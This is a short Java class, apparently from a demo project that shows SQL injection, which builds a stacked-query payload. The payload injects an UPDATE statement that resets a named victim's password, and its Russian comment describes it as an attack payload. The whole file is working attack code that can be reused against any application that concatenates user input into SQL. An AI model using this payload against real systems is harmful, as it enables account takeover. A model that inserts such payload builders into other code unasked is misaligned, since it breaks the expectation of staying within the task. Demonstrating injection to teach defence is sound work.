package io.tennis_scoreboard.demo.payload;

/**
 * Формирует "полезную нагрузку" для атаки со сменой пароля через сложенный запрос.
 */
public class UpdateInjectionPayload implements InjectionPayload {

    private final String victimUsername;
    private final String newPassword;

    public UpdateInjectionPayload(String victimUsername, String newPassword) {
        this.victimUsername = victimUsername;
        this.newPassword = newPassword;
    }

    /**
     * @return Готовая строка для инъекции, например: ' ; UPDATE demo_users_oop SET password = 'new_pass' WHERE username = 'victim' --
     */
    @Override
    public String get() {
        return String.format("dummy' ; UPDATE demo_users SET demo_password = '%s' WHERE demo_username = '%s' -- ",
                newPassword, victimUsername);
    }
}